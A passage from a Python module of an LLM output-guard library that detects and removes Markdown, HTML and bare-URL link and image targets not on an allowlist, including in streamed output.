        if text[start : start + 1] in ("'", '"'):
            pos = start + 1
        else:
            pos = start if pattern is _CSS_URL else max(match.end(), pos + 1)


def _css_values(css: str, *patterns: re.Pattern[str]) -> Iterator[str]:
    """Every string and ``url(...)`` in the CSS, quotes included."""
    for pattern in patterns or (_CSS_STRING, _CSS_URL):
        for match in _overlapping(pattern, css, 1):
            yield match.group(1)


def _label(label: str) -> str:
    """Reference labels match regardless of case and line breaks."""
    label = re.sub(r"[\r\n][ \t>]*", " ", label)
    return " ".join(label.split()).lower().upper().casefold()


def _resolved(text: str) -> tuple[str, list[int] | None]:
    """``text`` without escapes, and where each of its characters came from."""
    if "&" not in text and "\\" not in text:
        return text, None
    parts: list[str] = []
    offsets: list[int] = []
    pos = 0
    for match in _ENTITIES_AND_ESCAPES.finditer(text):
        # An escaped "<" or space is text: it doesn't end a URL.
        char = _BARE_STOP.sub("\ufffd", _decode(match))
        parts += text[pos : match.start()], char
        offsets.extend(range(pos, match.start()))
        offsets.extend([match.start()] * len(char))
        pos = match.end()
    parts.append(text[pos:])
    offsets.extend(range(pos, len(text) + 1))
    return "".join(parts), offsets


def _bare_end(view: str, start: int) -> int:
    """Where a bare URL ends: closing punctuation belongs to the sentence."""
    depth = {"(": 0, "[": 0}
    end = len(view)
    for match in _BARE_DELIMITER.finditer(view, start):
        char = match.group()
        if char in depth:
            depth[char] += 1
        elif char in ")]":
            opening = "(" if char == ")" else "["
            if not depth[opening]:
                end = match.start()
                break
            depth[opening] -= 1
        else:
            end = match.start()
            break
    url = view[start:end]
    return start + len(url.rstrip("?!.,:;*_~'\ufffd"))


def _tags(text: str) -> tuple[list[_Tag], int]:
    """The complete HTML tags, and where the first unfinished one that loads its href starts."""
    syntax = [(m.start(), m.group()) for m in _TAG_SYNTAX.finditer(text)]
    # ends[i]: where a tag ends when read from syntax[i] on, outside quotes.
    # Built from the back, so no part of the text is read twice.
    ends: list[int | None] = [None] * (len(syntax) + 1)
    after_quote: dict[str, int | None] = {'"': None, "'": None}
    for i in range(len(syntax) - 1, -1, -1):
        pos, char = syntax[i]
        if char in after_quote:
            closing = after_quote[char]
            ends[i] = None if closing is None else ends[closing + 1]
            after_quote[char] = i
        else:
            ends[i] = pos + 1 if char == ">" else None
    positions = [pos for pos, _ in syntax]
    tags: list[_Tag] = []
    broken = len(text)
    for match in _TAG_START.finditer(text):
        if tags and match.start() < tags[-1].end:
            continue
        start, name = match.start(), match.group(1).lower()
        end = ends[bisect_right(positions, start)]
        if end is not None:
            valid = _HTML_TAG.fullmatch(text, start, end) is not None
            tags.append(_Tag(start, end, name, valid))
        elif name in _HREF_LOADS:
            broken = min(broken, start)
    return tags, broken


#: The beginning of a URL whose host may not be complete yet. No longer than what
#: a guarded stream keeps back by default, so none of it has been shown.
_UNFINISHED = re.compile(r"(?:[A-Za-z][A-Za-z0-9+.\-]{0,31}:)?[/\\]{0,2}[\w.\-:\[\]]{0,100}\Z")


def _without_unfinished(text: str) -> str:
    match = _UNFINISHED.search(text, max(0, len(text) - 140))
    return text[: match.start()] if match else text


def _find(text: str, allowlist: URLAllowlist, images_only: bool) -> list[_Finding]:
    findings = _Scanner(text, allowlist).findings
    return [f for f in findings if f.loads] if images_only else findings


# ---------------------------------------------------------------------------
# Taking targets out
# ---------------------------------------------------------------------------

#: Taking a link out can bring together the parts of another one. Honest text
#: needs one pass; whatever still holds a link after this many was built to.
_MAX_PASSES = 10
_LINK_SYNTAX = re.compile(r"[\[\]<>=:/\\&]|www\.", re.IGNORECASE)


def _guard(text: str, allowlist: URLAllowlist, images_only: bool) -> str:
    for _ in range(_MAX_PASSES):
        findings = _find(text, allowlist, images_only)
        if not findings:
            return text
        text = _apply(text, findings)
    if _find(text, allowlist, images_only):
        # Without these characters nothing can be a target.
        text = _LINK_SYNTAX.sub(" ", text)
    return text


def _apply(text: str, findings: list[_Finding]) -> str:
    edits = {edit for finding in findings for edit in finding.edits}
    edits.update(_closing_tags(text, findings))
    parts: list[str] = []
    pos = 0
    for start, end, replacement in sorted(edits, key=lambda e: (e[0], -e[1])):
        if start >= pos:
            parts += text[pos:start], replacement
        pos = max(pos, end)
    parts.append(text[pos:])
    return "".join(parts)


def _closing_tags(text: str, findings: list[_Finding]) -> Iterator[_Edit]:
    """One closing tag for each opening tag that is taken out."""
    opened = sorted({(f.tag.start, f.tag.name) for f in findings if f.tag is not None})
    if not opened:
        return
    pending: Counter[str] = Counter()
    i = 0
    for match in _TAG_CLOSE.finditer(text):
        while i < len(opened) and opened[i][0] < match.start():
            pending[opened[i][1]] += 1
            i += 1
        name = match.group(1).lower()
        if pending[name]:
            pending[name] -= 1
            yield match.start(), match.end(), ""


# ---------------------------------------------------------------------------
# Public API
# ---------------------------------------------------------------------------


class MarkdownLinkDetector(Detector):
    """Report every link and image target that ``allowlist`` doesn't allow.

    Covers inline and reference links and images, autolinks, bare URLs and raw
    HTML. Each signal's ``span`` is the target itself; for a use of a reference
    (``![logo][ref]``) it is the whole construct, because the target is
    elsewhere. ``metadata["kind"]`` is one of ``image``, ``link``,
    ``definition``, ``autolink``, ``url`` and ``html``.

    With ``images_only=True`` only targets that a renderer fetches by itself
    are reported: images, and HTML such as ``<iframe src>``. Links that leak on
    a click are then left to you.

    In the middle of a stream, a URL at the very end is judged once its host is
    complete.
    """

    def __init__(
        self,
        allowlist: URLAllowlist,
        images_only: bool = False,
        name: str = "markdown-links",
    ) -> None:
        self._allowlist = allowlist
        self._images_only = images_only
        self._name = name

    @property
    def name(self) -> str:
        return self._name

    @property
    def category(self) -> OwaspCategory:
        return OwaspCategory.LLM05_OUTPUT_HANDLING

    @property
    def boundaries(self) -> tuple[Boundary, ...]:
        return (Boundary.OUTPUT, Boundary.STREAM)

    def inspect(self, payload: Payload, ctx: Context) -> Iterable[Signal]:
        text = payload.text
        if payload.metadata.get("partial"):  # "https://docs.exa" may still become an allowed URL
            text = _without_unfinished(text)
        for finding in _find(text, self._allowlist, self._images_only):
            yield Signal(
                detector=self._name,
                category=self.category,
                severity=Severity.HIGH,
                message=f"{finding.kind} target is not on the allowlist",
                span=(finding.start, finding.end),
                matched_text=text[finding.start : finding.end],
                metadata={"kind": finding.kind},
            )


def link_guard_enforcer(
    allowlist: URLAllowlist, images_only: bool = False, name: str = "link-guard"
) -> TransformEnforcer:
    """A :class:`~soweak.enforcers.TransformEnforcer` that takes targets out.

    Images that are not allowed disappear, links become their text, and URLs
    that are their own text become :data:`LINK_REMOVED`. Text without such
    targets comes back unchanged, and :class:`MarkdownLinkDetector` finds
    nothing in the result. ``images_only`` means the same as it does there.
    """

    def _transform(text: str) -> str:
        return _guard(text, allowlist, images_only)

    return TransformEnforcer(_transform, name=name)


__all__ = ["LINK_REMOVED", "MarkdownLinkDetector", "link_guard_enforcer"]
